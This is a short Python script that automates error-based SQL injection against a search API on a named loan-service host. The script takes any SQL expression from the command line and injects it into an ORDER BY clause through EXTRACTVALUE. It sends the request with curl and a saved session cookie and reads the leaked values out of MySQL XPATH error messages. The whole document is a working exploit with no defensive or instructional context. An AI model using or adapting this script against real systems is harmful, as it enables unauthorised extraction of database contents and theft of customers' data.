#!/usr/bin/env python3
import sys, subprocess, urllib.parse, json, re
IP="203.0.113.10"; H="s15.loan.flexicred.world"
expr=sys.argv[1]
sql=f"x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,{expr})))#"
url=f"https://{H}/api/requests/search?q="+urllib.parse.quote(sql,safe='')
out=subprocess.run(["curl","-sk","--resolve",f"{H}:443:{IP}","-b","/tmp/jar.txt",url],capture_output=True,text=True).stdout
try:
    d=json.loads(out); m=d.get("message","")+"\n"+d.get("trace","")
except Exception:
    m=out
r=re.search(r"XPATH syntax error: '([^']*)'",m)
print(r.group(1) if r else "NO-LEAK: "+out[:200])
